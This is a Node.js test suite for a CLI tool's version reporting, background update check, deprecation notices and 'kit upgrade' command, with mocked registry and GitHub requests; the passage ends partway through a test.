/**
 * Tests for src/version.js, src/update-check.js, and src/commands/upgrade.js
 */
import { test, describe, beforeEach, afterEach } from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import { VERSION, PACKAGE_NAME, REPOSITORY } from '../src/package-info.js';
import {
  isNewer,
  cacheIsStale,
  updateCheckAllowed,
  noticeIfOutdated,
  refreshLatest,
  refreshDeprecation,
  refreshLatestInBackground,
  deprecationCacheIsStale,
  cachedDeprecation,
  upgradeHint,
  OK,
  NOT_FOUND,
  UNREACHABLE,
  DISABLED,
  NPM,
  GITHUB,
  STABLE_BRANCH,
  RELEASE_CHANNEL,
} from '../src/update-check.js';
import { detectInstaller, upgradeArgv, upgradeCommand } from '../src/commands/upgrade.js';
import { detectInstaller as sharedDetectInstaller } from '../src/installer.js';
import config from '../src/config.js';
import { runCommand, findSubcommand } from './helpers.js';

const pkg = JSON.parse(readFileSync(new URL('../package.json', import.meta.url), 'utf8'));

// The update check reads config and env. Save and restore both around each test,
// and clear CI, which is set in the very environment these tests run in.
const CACHE_KEYS = [
  'updateCheck',
  'updateCheckedAt',
  'updateLatestVersion',
  'updateLatestPackage',
  'updateDeprecatedMessage',
  'updateDeprecatedVersion',
  'updateDeprecatedPackage',
  'updateDeprecationCheckedAt',
];
let snapshot;

beforeEach(() => {
  snapshot = {
    config: Object.fromEntries(CACHE_KEYS.map((k) => [k, config.get(k)])),
    CI: process.env.CI,
    KIT_NO_UPDATE_CHECK: process.env.KIT_NO_UPDATE_CHECK,
    KIT_REGISTRY: process.env.KIT_REGISTRY,
    fetch: globalThis.fetch,
  };
  delete process.env.CI;
  delete process.env.KIT_NO_UPDATE_CHECK;
  delete process.env.KIT_REGISTRY;
  config.set('updateCheck', true);
  config.set('updateCheckedAt', 0);
  config.set('updateLatestVersion', '');
  config.set('updateLatestPackage', PACKAGE_NAME);
  config.set('updateDeprecatedMessage', '');
  config.set('updateDeprecatedVersion', '');
  config.set('updateDeprecatedPackage', '');
  config.set('updateDeprecationCheckedAt', 0);
});

afterEach(() => {
  for (const k of CACHE_KEYS) config.set(k, snapshot.config[k]);
  for (const key of ['CI', 'KIT_NO_UPDATE_CHECK', 'KIT_REGISTRY']) {
    if (snapshot[key] === undefined) delete process.env[key];
    else process.env[key] = snapshot[key];
  }
  globalThis.fetch = snapshot.fetch;
});

// ── version ────────────────────────────────────────────────────────────────

describe('version', () => {
  test('comes from package.json', () => {
    assert.equal(VERSION, pkg.version);
  });

  test('is a semver string', () => {
    assert.match(VERSION, /^\d+\.\d+\.\d+/);
  });

  test('is not hardcoded anywhere in src', () => {
    // A literal version string in src/ is the drift this module exists to stop.
    const files = ['src/program.js', 'bin/kit.js'];
    for (const file of files) {
      const body = readFileSync(new URL(`../${file}`, import.meta.url), 'utf8');
      assert.ok(!body.includes(`'${pkg.version}'`), `${file} hardcodes the version`);
    }
  });
});

// ── isNewer ────────────────────────────────────────────────────────────────

describe('isNewer', () => {
  const cases = [
    ['1.0.1', '1.0.0', true, 'patch bump'],
    ['1.1.0', '1.0.9', true, 'minor beats higher patch'],
    ['2.0.0', '1.99.99', true, 'major beats higher minor'],
    ['1.0.0', '1.0.0', false, 'equal'],
    ['1.0.0', '1.0.1', false, 'older patch'],
    ['1.0.0', '2.0.0', false, 'older major'],
    ['1.0.10', '1.0.9', true, 'numeric, not lexical'],
    ['2.0.0', '2.0.0-rc.1', true, 'release beats its prerelease'],
    ['2.0.0-rc.1', '2.0.0', false, 'prerelease loses to its release'],
    ['2.0.0-rc.2', '2.0.0-rc.1', true, 'later prerelease'],
    ['2.0.0-rc.10', '2.0.0-rc.9', true, 'prerelease number, not lexical'],
    ['2.0.0-rc.9', '2.0.0-rc.10', false, 'earlier prerelease number'],
    ['2.0.0-beta.2', '2.0.0-alpha.11', true, 'alphanumeric identifier decides first'],
    ['2.0.0-rc.1', '2.0.0-rc', true, 'more identifiers win a tie'],
    ['2.0.0-rc', '2.0.0-rc.1', false, 'fewer identifiers lose a tie'],
    ['2.0.0-alpha', '2.0.0-1', true, 'alphanumeric outranks numeric'],
    ['v1.0.1', '1.0.0', true, 'leading v tolerated'],
  ];

  for (const [candidate, current, want, label] of cases) {
    test(`${label}: ${candidate} vs ${current} -> ${want}`, () => {
      assert.equal(isNewer(candidate, current), want);
    });
  }

  test('treats unparseable input as not newer', () => {
    assert.equal(isNewer('latest', '1.0.0'), false);
    assert.equal(isNewer('', '1.0.0'), false);
    assert.equal(isNewer(undefined, '1.0.0'), false);
    assert.equal(isNewer('1.0.1', 'garbage'), false);
  });
});

// ── updateCheckAllowed ─────────────────────────────────────────────────────

describe('updateCheckAllowed', () => {
  test('allowed by default', () => {
    assert.equal(updateCheckAllowed({}), true);
  });

  test('KIT_NO_UPDATE_CHECK turns it off', () => {
    assert.equal(updateCheckAllowed({ KIT_NO_UPDATE_CHECK: '1' }), false);
  });

  test('KIT_NO_UPDATE_CHECK=0 leaves it on', () => {
    assert.equal(updateCheckAllowed({ KIT_NO_UPDATE_CHECK: '0' }), true);
  });

  test('CI turns it off, so pipelines make no outbound request', () => {
    assert.equal(updateCheckAllowed({ CI: 'true' }), false);
  });

  test('CI=false leaves it on', () => {
    assert.equal(updateCheckAllowed({ CI: 'false' }), true);
  });

  test('the config toggle turns it off', () => {
    config.set('updateCheck', false);
    assert.equal(updateCheckAllowed({}), false);
  });
});

// ── noticeIfOutdated ───────────────────────────────────────────────────────

describe('noticeIfOutdated', () => {
  test('prints when the cache holds a newer version', () => {
    config.set('updateLatestVersion', '9.9.9');
    const lines = [];
    const notice = noticeIfOutdated({ write: (s) => lines.push(s), current: '1.0.0', installer: 'npm' });
    assert.ok(notice);
    assert.match(lines[0], /1\.0\.0 -> 9\.9\.9/);
    assert.match(lines[0], /kit upgrade/);
  });

  test('says nothing when the cache matches the running version', () => {
    config.set('updateLatestVersion', '1.0.0');
    const lines = [];
    assert.equal(noticeIfOutdated({ write: (s) => lines.push(s), current: '1.0.0' }), null);
    assert.equal(lines.length, 0);
  });

  test('says nothing when the cache is empty', () => {
    const lines = [];
    assert.equal(noticeIfOutdated({ write: (s) => lines.push(s), current: '1.0.0' }), null);
    assert.equal(lines.length, 0);
  });

  test('says nothing when the check is disabled', () => {
    config.set('updateLatestVersion', '9.9.9');
    config.set('updateCheck', false);
    const lines = [];
    assert.equal(noticeIfOutdated({ write: (s) => lines.push(s), current: '1.0.0' }), null);
    assert.equal(lines.length, 0);
  });

  test('makes no network request', () => {
    config.set('updateLatestVersion', '9.9.9');
    let called = false;
    globalThis.fetch = async () => { called = true; return { ok: true, json: async () => ({}) }; };
    noticeIfOutdated({ write: () => {}, current: '1.0.0' });
    assert.equal(called, false);
  });

  test('defaults to writing on stderr, not stdout', () => {
    config.set('updateLatestVersion', '9.9.9');
    const logs = [];
    const errors = [];
    const origLog = console.log;
    const origErr = console.error;
    console.log = (...a) => logs.push(a.join(' '));
    console.error = (...a) => errors.push(a.join(' '));
    try {
      noticeIfOutdated({ current: '1.0.0' });
    } finally {
      console.log = origLog;
      console.error = origErr;
    }
    assert.equal(logs.length, 0);
    assert.equal(errors.length, 1);
  });
});

// ── cacheIsStale ───────────────────────────────────────────────────────────

describe('cacheIsStale', () => {
  test('a never-checked cache is stale', () => {
    assert.equal(cacheIsStale(Date.now()), true);
  });

  test('a cache written just now is fresh', () => {
    config.set('updateCheckedAt', 1_000_000_000_000);
    assert.equal(cacheIsStale(1_000_000_000_000 + 60_000), false);
  });

  test('a cache older than a day is stale', () => {
    config.set('updateCheckedAt', 1_000_000_000_000);
    assert.equal(cacheIsStale(1_000_000_000_000 + 25 * 60 * 60 * 1000), true);
  });
});

// ── refreshLatest ──────────────────────────────────────────────────────────

describe('refreshLatest on the npm channel', () => {
  test('reads the version and caches it', async () => {
    globalThis.fetch = async () => ({ ok: true, status: 200, json: async () => ({ version: '3.2.1' }) });
    assert.deepEqual(await refreshLatest({ force: true, channel: NPM }), { status: OK, version: '3.2.1', source: NPM });
    assert.equal(config.get('updateLatestVersion'), '3.2.1');
    assert.ok(config.get('updateCheckedAt') > 0);
  });

  test('asks the npm registry for the package', async () => {
    let url;
    globalThis.fetch = async (u) => { url = u; return { ok: true, status: 200, json: async () => ({ version: '1.0.0' }) }; };
    await refreshLatest({ force: true, channel: NPM });
    // Built from package.json, so renaming the package cannot break the check.
    assert.equal(url, `https://registry.npmjs.org/${PACKAGE_NAME}/latest`);
  });

  test('sends a descriptive User-Agent header', async () => {
    let headers;
    globalThis.fetch = async (u, opts) => { headers = opts.headers; return { ok: true, status: 200, json: async () => ({ version: '1.0.0' }) }; };
    await refreshLatest({ force: true, channel: NPM });
    assert.match(headers['User-Agent'], /^kit-cli\//);
  });

  test('leaves a scoped name unencoded, which is what the registry serves', async () => {
    let url;
    globalThis.fetch = async (u) => { url = u; return { ok: true, status: 200, json: async () => ({ version: '1.0.0' }) }; };
    await refreshLatest({ force: true, channel: NPM });
    assert.ok(!String(url).includes('%2F'), 'the scope separator must stay a slash');
  });

  test('honors KIT_REGISTRY for mirrors', async () => {
    process.env.KIT_REGISTRY = 'https://npm.internal.example/';
    let url;
    globalThis.fetch = async (u) => { url = u; return { ok: true, status: 200, json: async () => ({ version: '1.0.0' }) }; };
    await refreshLatest({ force: true, channel: NPM });
    assert.equal(url, `https://npm.internal.example/${PACKAGE_NAME}/latest`);
  });

  test('reports not-found for an unpublished package, without asking GitHub', async () => {
    const urls = [];
    globalThis.fetch = async (u) => { urls.push(String(u)); return { ok: false, status: 404, json: async () => ({}) }; };
    const r = await refreshLatest({ force: true, channel: NPM });
    assert.equal(r.status, NOT_FOUND);
    assert.equal(r.version, null);
    assert.equal(urls.length, 1);
  });

  test('reports unreachable for a server error', async () => {
    globalThis.fetch = async () => ({ ok: false, status: 500, json: async () => ({}) });
    assert.equal((await refreshLatest({ force: true, channel: NPM })).status, UNREACHABLE);
  });

  test('reports unreachable when the request throws, rather than propagating', async () => {
    globalThis.fetch = async () => { throw new Error('ENOTFOUND'); };
    assert.equal((await refreshLatest({ force: true, channel: NPM })).status, UNREACHABLE);
  });

  test('reports unreachable on a response with no version', async () => {
    globalThis.fetch = async () => ({ ok: true, status: 200, json: async () => ({}) });
    assert.equal((await refreshLatest({ force: true, channel: NPM })).status, UNREACHABLE);
  });

  test('makes no automatic request when the check is disabled', async () => {
    config.set('updateCheck', false);
    let called = false;
    globalThis.fetch = async () => { called = true; return { ok: true, status: 200, json: async () => ({}) }; };
    assert.equal((await refreshLatest({ force: true, channel: NPM })).status, DISABLED);
    assert.equal(called, false);
  });

  test('an explicit request runs even when the notice is disabled', async () => {
    // `kit upgrade` must work for someone who turned the background notice off.
    config.set('updateCheck', false);
    globalThis.fetch = async () => ({ ok: true, status: 200, json: async () => ({ version: '5.0.0' }) });
    const r = await refreshLatest({ force: true, automatic: false, channel: NPM });
    assert.equal(r.status, OK);
    assert.equal(r.version, '5.0.0');
  });

  test('serves a fresh cache without a request', async () => {
    config.set('updateLatestVersion', '2.0.0');
    config.set('updateLatestPackage', PACKAGE_NAME);
    config.set('updateCheckedAt', Date.now());
    let called = false;
    globalThis.fetch = async () => { called = true; return { ok: true, status: 200, json: async () => ({}) }; };
    assert.deepEqual(await refreshLatest({ channel: NPM }), { status: OK, version: '2.0.0' });
    assert.equal(called, false);
  });

  test('records which package the cached version came from', async () => {
    config.set('updateLatestPackage', '');
    globalThis.fetch = async () => ({ ok: true, status: 200, json: async () => ({ version: '3.0.0' }) });
    await refreshLatest({ force: true, channel: NPM });
    assert.equal(config.get('updateLatestPackage'), PACKAGE_NAME);
  });
});

// ── refreshLatest on the GitHub channel ────────────────────────────────────

describe('refreshLatest on the GitHub channel', () => {
  // Answers each request in order.
  function respond(...replies) {
    const urls = [];
    const headers = [];
    globalThis.fetch = async (u, opts = {}) => {
      urls.push(String(u));
      headers.push(opts.headers || {});
      const r = replies[Math.min(urls.length - 1, replies.length - 1)];
      return { ok: r.status >= 200 && r.status < 300, status: r.status, json: async () => r.body ?? {} };
    };
    return { urls, headers };
  }

  const stable = (version, name = PACKAGE_NAME) => ({ status: 200, body: { name, version } });

  test('is the channel this release uses', () => {
    assert.equal(RELEASE_CHANNEL, GITHUB);
    assert.equal(pkg.kit.releaseChannel, 'github');
  });

  test('reads the version on the stable branch', async () => {
    respond(stable('0.3.0'));
    assert.deepEqual(await refreshLatest({ force: true }), { status: OK, version: '0.3.0', source: GITHUB });
  });

  test('caches the GitHub version, so the notice can use it', async () => {
    respond(stable('0.3.0'));
    await refreshLatest({ force: true });
    assert.equal(config.get('updateLatestVersion'), '0.3.0');
    assert.equal(config.get('updateLatestPackage'), PACKAGE_NAME);
  });

  test('asks only for package.json on the stable branch, never npm', async () => {
    // Releases on the GitHub channel don't go to npm, so npm has no say in
    // which version is newest, even with KIT_REGISTRY set.
    process.env.KIT_REGISTRY = 'https://npm.internal.example/';
    const { urls } = respond(stable('0.3.0'));
    await refreshLatest({ force: true });
    assert.deepEqual(urls, [`https://raw.githubusercontent.com/${REPOSITORY}/${STABLE_BRANCH}/package.json`]);
  });

  test('sends the same User-Agent to GitHub', async () => {
    const { headers } = respond(stable('0.3.0'));
    await refreshLatest({ force: true });
    assert.match(headers[0]['User-Agent'], /^kit-cli\//);
  });

  test('reports not-found when there is no stable branch yet', async () => {
    respond({ status: 404 });
    assert.equal((await refreshLatest({ force: true })).status, NOT_FOUND);
  });

  test('ignores a stable branch that holds another package', async () => {
    respond(stable('9.0.0', 'some-other-package'));
    const r = await refreshLatest({ force: true });
    assert.equal(r.status, NOT_FOUND);
    assert.equal(config.get('updateLatestVersion'), '');
  });

  test('reports unreachable when GitHub fails', async () => {
    respond({ status: 500 });
    assert.equal((await refreshLatest({ force: true })).status, UNREACHABLE);
  });

  test('reports unreachable when the request throws', async () => {
    globalThis.fetch = async () => { throw new Error('ENOTFOUND'); };
    assert.equal((await refreshLatest({ force: true })).status, UNREACHABLE);
  });

  test('reports unreachable on a stable package.json with no version', async () => {
    respond({ status: 200, body: { name: PACKAGE_NAME } });
    assert.equal((await refreshLatest({ force: true })).status, UNREACHABLE);
  });
});

// ── detectInstaller ────────────────────────────────────────────────────────

describe('detectInstaller', () => {
  const cases = [
    ['/usr/local/lib/node_modules/kit-cli/src/commands/upgrade.js', 'npm'],
    ['/home/me/.nvm/versions/node/v22.0.0/lib/node_modules/kit-cli/src/commands/upgrade.js', 'npm'],
    ['/home/me/.local/share/pnpm/global/5/node_modules/kit-cli/src/commands/upgrade.js', 'pnpm'],
    ['/home/me/.pnpm/kit-cli/src/commands/upgrade.js', 'pnpm'],
    ['/home/me/.bun/install/global/node_modules/kit-cli/src/commands/upgrade.js', 'bun'],
    ['/opt/homebrew/Cellar/kit-cli/1.0.0/libexec/src/commands/upgrade.js', 'brew'],
    ['/usr/local/Cellar/kit-cli/1.0.0/libexec/src/commands/upgrade.js', 'brew'],
    ['/home/me/.config/yarn/global/node_modules/kit-cli/src/commands/upgrade.js', 'yarn'],
    ['/Users/me/code/kit-cli/src/commands/upgrade.js', 'source'],
  ];

  for (const [path, want] of cases) {
    test(`${want}: ${path.slice(0, 52)}`, () => {
      assert.equal(detectInstaller(path), want);
    });
  }

  test('handles Windows separators', () => {
    assert.equal(
      detectInstaller('C:\\Users\\me\\AppData\\Roaming\\npm\\node_modules\\kit-cli\\src\\commands\\upgrade.js'),
      'npm'
    );
  });

  test('a git checkout reports source, not npm', () => {
    // `npm link` leaves the real path inside the working tree, so an upgrade
    // there must tell the user to use git rather than run a global install.
    assert.equal(detectInstaller('/Users/me/dev/kit-cli/src/commands/upgrade.js'), 'source');
  });
});

// ── upgradeArgv ────────────────────────────────────────────────────────────

describe('upgradeArgv', () => {
  test('npm installs the latest globally', () => {
    assert.deepEqual(upgradeArgv('npm'), ['npm', 'install', '-g', `${PACKAGE_NAME}@latest`]);
  });

  test('the target comes from package.json, not a literal', () => {
    // Renaming the package must not leave `kit upgrade` pointing at the old name.
    assert.ok(upgradeArgv('npm').some((part) => part.startsWith(`${PACKAGE_NAME}@`)));
  });

  test('every manager has a command', () => {
    for (const m of ['npm', 'pnpm', 'yarn', 'bun', 'brew']) {
      assert.ok(Array.isArray(upgradeArgv(m)), `no command for ${m}`);
    }
  });

  test('source has no command, so the caller must handle it', () => {
    assert.equal(upgradeArgv('source'), null);
  });

  test('a GitHub release installs the stable branch', () => {
    assert.deepEqual(upgradeArgv('npm', GITHUB), ['npm', 'install', '-g', `github:${REPOSITORY}#${STABLE_BRANCH}`]);
  });

  test('every manager but brew can install the stable branch', () => {
    for (const m of ['npm', 'pnpm', 'yarn', 'bun']) {
      const argv = upgradeArgv(m, GITHUB);
      assert.ok(Array.isArray(argv), `no GitHub command for ${m}`);
      assert.ok(argv.includes(`github:${REPOSITORY}#${STABLE_BRANCH}`), `${m} does not install the stable branch`);
    }
    assert.equal(upgradeArgv('brew', GITHUB), null);
  });

  test('no command goes through a shell string', () => {
    // argv arrays reach execve directly. A string would invite quoting bugs.
    for (const source of [NPM, GITHUB]) {
      for (const m of ['npm', 'pnpm', 'yarn', 'bun', 'brew']) {
        for (const part of upgradeArgv(m, source) ?? []) {
          assert.equal(typeof part, 'string');
          assert.ok(!/[;&|`$]/.test(part), `shell metacharacter in ${m}: ${part}`);
        }
      }
    }
  });
});

// ── the upgrade command ────────────────────────────────────────────────────

describe('kit upgrade', () => {
  const run = (argv, responses) => runCommand(upgradeCommand, argv, { responses });
  const onNpm = () => upgradeCommand({ channel: NPM });

  test('reports when already up to date', async () => {
    const res = await run(['--check'], { name: PACKAGE_NAME, version: VERSION });
    assert.match(res.out, new RegExp(`kit ${VERSION.replace(/\./g, '\\.')} is up to date`));
  });

  test('--check reports a newer release on the stable branch without installing', async () => {
    const res = await run(['--check'], { name: PACKAGE_NAME, version: '99.0.0' });
    assert.match(res.out, /Update available/);
    assert.match(res.out, /99\.0\.0/);
    assert.equal(res.exitCode, undefined);
  });

  test('--check on the npm channel reports a newer npm version', async () => {
    const res = await runCommand(onNpm, ['--check'], { responses: { version: '99.0.0' } });
    assert.match(res.out, /Update available/);
    assert.match(res.out, /99\.0\.0/);
  });

  test('exits non-zero and names GitHub when GitHub cannot be reached', async () => {
    const res = await runCommand(upgradeCommand, ['--check'], { responses: { __status: 500 } });
    assert.equal(res.exitCode, 1);
    assert.match(res.err, /Could not reach GitHub/);
    assert.doesNotMatch(res.err, /KIT_REGISTRY/);
  });

  test('on the npm channel, names the registry and KIT_REGISTRY when unreachable', async () => {
    const res = await runCommand(onNpm, ['--check'], { responses: { __status: 500 } });
    assert.equal(res.exitCode, 1);
    assert.match(res.err, /Could not reach the registry/);
    assert.match(res.err, /KIT_REGISTRY/);
  });

  test('says there is no release yet on a 404, not "unreachable"', async () => {
    const res = await runCommand(upgradeCommand, ['--check'], { responses: { __status: 404 } });
    assert.equal(res.exitCode, 1);
    assert.match(res.err, /has no release yet/);
    assert.doesNotMatch(res.err, /Could not reach/);
  });

  test('points at the GitHub install when there is no release', async () => {
    const res = await runCommand(upgradeCommand, ['--check'], { responses: { __status: 404 } });
    assert.match(res.err, new RegExp(`npm install -g github:${REPOSITORY}`));
  });

  test('is registered with --check and --dry-run', () => {
    const cmd = upgradeCommand();
    const flags = cmd.options.map((o) => o.long);
    assert.ok(flags.includes('--check'));
    assert.ok(flags.includes('--dry-run'));
  });

  test('has a description, so the command tree test passes', () => {
    assert.ok(upgradeCommand().description());
  });
});

// ── the entrypoint ─────────────────────────────────────────────────────────

describe('bin/kit.js wiring', () => {
  const entry = readFileSync(new URL('../bin/kit.js', import.meta.url), 'utf8');

  test('prints the notice before parsing, so a process.exit cannot skip it', () => {
    assert.ok(entry.indexOf('noticeIfOutdated') < entry.indexOf('parseAsync'));
  });

  test('suppresses the notice and the refresh for upgrade and __complete', () => {
    assert.match(entry, /QUIET_COMMANDS = new Set\(\['upgrade', '__complete'\]\)/);
    assert.match(entry, /if \(!quiet\) noticeIfOutdated\(\)/);
    assert.match(entry, /if \(!quiet\) refreshLatestInBackground\(\)/);
  });

  test('does not await the background refresh', () => {
    assert.doesNotMatch(entry, /await refreshLatestInBackground/);
  });
});

// ── the cache is keyed by package name ─────────────────────────────────────

describe('cache keyed by package name', () => {
  test('ignores a version cached under a different package name', () => {
    // This package was briefly named kit-cli, which belongs to another author on
    // npm. A cache that forgets the name keeps pointing at a stranger's release.
    config.set('updateLatestVersion', '0.0.4');
    config.set('updateLatestPackage', 'kit-cli');
    config.set('updateCheckedAt', Date.now());

    const lines = [];
    const notice = noticeIfOutdated({ write: (s) => lines.push(s), current: '0.0.1' });
    assert.equal(notice, null);
    assert.equal(lines.length, 0);
  });

  test('uses a version cached under the current package name', () => {
    config.set('updateLatestVersion', '9.9.9');
    config.set('updateLatestPackage', PACKAGE_NAME);
    config.set('updateCheckedAt', Date.now());

    const lines = [];
    assert.ok(noticeIfOutdated({ write: (s) => lines.push(s), current: '0.0.1' }));
    assert.match(lines[0], /9\.9\.9/);
  });

  test('treats a cache from another package as stale', () => {
    config.set('updateLatestPackage', 'kit-cli');
    config.set('updateCheckedAt', Date.now());
    assert.equal(cacheIsStale(Date.now()), true);
  });

  test('refetches rather than serving another package version', async () => {
    config.set('updateLatestVersion', '0.0.4');
    config.set('updateLatestPackage', 'kit-cli');
    config.set('updateCheckedAt', Date.now());

    let called = false;
    globalThis.fetch = async () => {
      called = true;
      return { ok: true, status: 200, json: async () => ({ version: '1.2.3' }) };
    };
    const r = await refreshLatest({ channel: NPM });
    assert.equal(called, true, 'a foreign cache must not be served');
    assert.equal(r.version, '1.2.3');
  });
});

// ── the notice for a source checkout ───────────────────────────────────────

describe('notice for a source checkout', () => {
  beforeEach(() => config.set('updateLatestVersion', '9.9.9'));

  test('tells a source checkout to use git, not kit upgrade', () => {
    // `kit upgrade` refuses to run in a checkout, so pointing at it is a dead end.
    const lines = [];
    noticeIfOutdated({ write: (s) => lines.push(s), current: '1.0.0', installer: 'source' });
    assert.equal(lines.length, 1);
    assert.match(lines[0], /git pull && npm install/);
    assert.doesNotMatch(lines[0], /kit upgrade/);
  });

  for (const installer of ['npm', 'pnpm', 'yarn', 'bun', 'brew']) {
    test(`tells a ${installer} install to run kit upgrade`, () => {
      const lines = [];
      noticeIfOutdated({ write: (s) => lines.push(s), current: '1.0.0', installer });
      assert.match(lines[0], /`kit upgrade`/);
      assert.doesNotMatch(lines[0], /git pull/);
    });
  }

  test('upgradeHint names the right command', () => {
    assert.equal(upgradeHint('source'), '`git pull && npm install`');
    assert.equal(upgradeHint('npm'), '`kit upgrade`');
  });

  test('detectInstaller moved to installer.js, and upgrade.js still exports it', () => {
    assert.equal(detectInstaller, sharedDetectInstaller);
  });

  test('update-check.js does not import the upgrade command', () => {
    // upgrade.js imports update-check.js. The reverse would be an import cycle.
    const body = readFileSync(new URL('../src/update-check.js', import.meta.url), 'utf8');
    assert.doesNotMatch(body, /commands\/upgrade\.js/);
  });
});

// ── deprecated versions ────────────────────────────────────────────────────

/** Caches a deprecation message as if refreshDeprecation() had stored it. */
function cacheDeprecation(message, version, packageName = PACKAGE_NAME) {
  config.set('updateDeprecatedMessage', message);
  config.set('updateDeprecatedVersion', version);
  config.set('updateDeprecatedPackage', packageName);
  config.set('updateDeprecationCheckedAt', Date.now());
}

describe('notice for a deprecated version', () => {
  test('shows the deprecation message and the upgrade command', () => {
    cacheDeprecation('Security fix in 1.0.2.', '1.0.1');
    config.set('updateLatestVersion', '1.0.2');
    const lines = [];
    const notice = noticeIfOutdated({ write: (s) => lines.push(s), current: '1.0.1', installer: 'npm' });
    assert.ok(notice);
    assert.equal(lines.length, 1);
    assert.match(lines[0], /kit 1\.0\.1 is deprecated: Security fix in 1\.0\.2\./);
    assert.match(lines[0], /Upgrade to 1\.0\.2 now\. Run `kit upgrade`\./);
  });

  test('tells a source checkout to use git', () => {
    cacheDeprecation('Broken release.', '1.0.1');
    config.set('updateLatestVersion', '1.0.2');
    const lines = [];
    noticeIfOutdated({ write: (s) => lines.push(s), current: '1.0.1', installer: 'source' });
    assert.match(lines[0], /is deprecated: Broken release\./);
    assert.match(lines[0], /git pull && npm install/);
    assert.doesNotMatch(lines[0], /kit upgrade/);
  });

  test('replaces the plain notice rather than adding to it', () => {
    cacheDeprecation('Broken release.', '1.0.1');
    config.set('updateLatestVersion', '1.0.2');
    const lines = [];
    noticeIfOutdated({ write: (s) => lines.push(s), current: '1.0.1', installer: 'npm' });
    assert.equal(lines.length, 1);
    assert.doesNotMatch(lines[0], /Update available/);
  });

  test('shows even when no newer version is cached', () => {
    // The latest-version cache can be empty, stale, or behind. The warning
    // still matters, so it does not depend on it.
    cacheDeprecation('Broken release.', '1.0.1');
    config.set('updateLatestVersion', '');
    const lines = [];
    const notice = noticeIfOutdated({ write: (s) => lines.push(s), current: '1.0.1', installer: 'npm' });
    assert.ok(notice);
    assert.match(lines[0], /is deprecated/);
    assert.match(lines[0], /Upgrade now\. Run `kit upgrade`\./);
  });

  test('shows even when the cached latest is the running version', () => {
    cacheDeprecation('Broken release.', '1.0.1');
    config.set('updateLatestVersion', '1.0.1');
    const lines = [];
    assert.ok(noticeIfOutdated({ write: (s) => lines.push(s), current: '1.0.1', installer: 'npm' }));
    assert.match(lines[0], /is deprecated/);
  });

  test('a version that is not deprecated gets only the plain notice', () => {
    cacheDeprecation('', '1.0.1');
    config.set('updateLatestVersion', '1.0.2');
    const lines = [];
    noticeIfOutdated({ write: (s) => lines.push(s), current: '1.0.1', installer: 'npm' });
    assert.equal(lines.length, 1);
    assert.match(lines[0], /^Update available: 1\.0\.1 -> 1\.0\.2\./);
    assert.doesNotMatch(lines[0], /deprecated/);
  });

  test('a version that is not deprecated and is current shows nothing', () => {
    cacheDeprecation('', '1.0.1');
    config.set('updateLatestVersion', '1.0.1');
    const lines = [];
    assert.equal(noticeIfOutdated({ write: (s) => lines.push(s), current: '1.0.1', installer: 'npm' }), null);
    assert.equal(lines.length, 0);
  });

  test('ignores a message cached for a different version', () => {
    // After an upgrade the cache still names the old version until the next
    // check. The new version must not inherit the old warning.
    cacheDeprecation('Broken release.', '1.0.1');
    const lines = [];
    assert.equal(noticeIfOutdated({ write: (s) => lines.push(s), current: '1.0.2', installer: 'npm' }), null);
    assert.equal(lines.length, 0);
    assert.equal(cachedDeprecation('1.0.2'), '');
  });

  test('ignores a message cached for a different package', () => {
    cacheDeprecation('Broken release.', '1.0.1', 'kit-cli');
    const lines = [];
    assert.equal(noticeIfOutdated({ write: (s) => lines.push(s), current: '1.0.1', installer: 'npm' }), null);
    assert.equal(lines.length, 0);
  });

  test('says nothing when the check is disabled', () => {
    cacheDeprecation('Broken release.', '1.0.1');
    process.env.KIT_NO_UPDATE_CHECK = '1';
    const lines = [];
    assert.equal(noticeIfOutdated({ write: (s) => lines.push(s), current: '1.0.1', installer: 'npm' }), null);
    assert.equal(lines.length, 0);
  });

  test('makes no network request', () => {
    cacheDeprecation('Broken release.', '1.0.1');
    let called = false;
    globalThis.fetch = async () => { called = true; return { ok: true, status: 200, json: async () => ({}) }; };
    noticeIfOutdated({ write: () => {}, current: '1.0.1', installer: 'npm' });
    assert.equal(called, false);
  });

  test('writes on stderr, not stdout', () => {
    cacheDeprecation('Broken release.', '1.0.1');
    const logs = [];
    const errors = [];
    const origLog = console.log;
    const origErr = console.error;
    console.log = (...a) => logs.push(a.join(' '));
    console.error = (...a) => errors.push(a.join(' '));
    try {
      noticeIfOutdated({ current: '1.0.1', installer: 'npm' });
    } finally {
      console.log = origLog;
      console.error = origErr;
    }
    assert.equal(logs.length, 0);
    assert.equal(errors.length, 1);
  });

  test('never throws, even when writing fails', () => {
    cacheDeprecation('Broken release.', '1.0.1');
    const write = () => { throw new Error('EPIPE'); };
    assert.equal(noticeIfOutdated({ write, current: '1.0.1', installer: 'npm' }), null);
  });
});

// ── refreshDeprecation ─────────────────────────────────────────────────────

describe('refreshDeprecation on the npm channel', () => {
  const versionDoc = (body) => async () => ({ ok: true, status: 200, json: async () => body });

  test('caches the message, keyed by package and running version', async () => {
    globalThis.fetch = versionDoc({ version: VERSION, deprecated: 'Security fix in 9.9.9.' });
    assert.deepEqual(await refreshDeprecation({ channel: NPM }), { status: OK, message: 'Security fix in 9.9.9.' });
    assert.equal(config.get('updateDeprecatedMessage'), 'Security fix in 9.9.9.');
    assert.equal(config.get('updateDeprecatedVersion'), VERSION);
    assert.equal(config.get('updateDeprecatedPackage'), PACKAGE_NAME);
    assert.ok(config.get('updateDeprecationCheckedAt') > 0);
    assert.equal(cachedDeprecation(), 'Security fix in 9.9.9.');
  });

  test('caches an empty message for a version that is not deprecated', async () => {
    globalThis.fetch = versionDoc({ version: VERSION });
    assert.deepEqual(await refreshDeprecation({ channel: NPM }), { status: OK, message: '' });
    assert.equal(config.get('updateDeprecatedVersion'), VERSION);
    assert.equal(cachedDeprecation(), '');
  });

  test('asks for the running version, not latest', async () => {
    let url;
    globalThis.fetch = async (u) => { url = u; return { ok: true, status: 200, json: async () => ({}) }; };
    await refreshDeprecation({ channel: NPM });
    assert.equal(url, `https://registry.npmjs.org/${PACKAGE_NAME}/${VERSION}`);
  });

  test('honors KIT_REGISTRY for mirrors', async () => {
    process.env.KIT_REGISTRY = 'https://npm.internal.example/';
    let url;
    globalThis.fetch = async (u) => { url = u; return { ok: true, status: 200, json: async () => ({}) }; };
    await refreshDeprecation({ channel: NPM });
    assert.equal(url, `https://npm.internal.example/${PACKAGE_NAME}/${VERSION}`);
  });

  test('sends the same User-Agent and a short timeout', async () => {
    let opts;
    globalThis.fetch = async (u, o) => { opts = o; return { ok: true, status: 200, json: async () => ({}) }; };
    await refreshDeprecation({ channel: NPM });
    assert.match(opts.headers['User-Agent'], /^kit-cli\//);
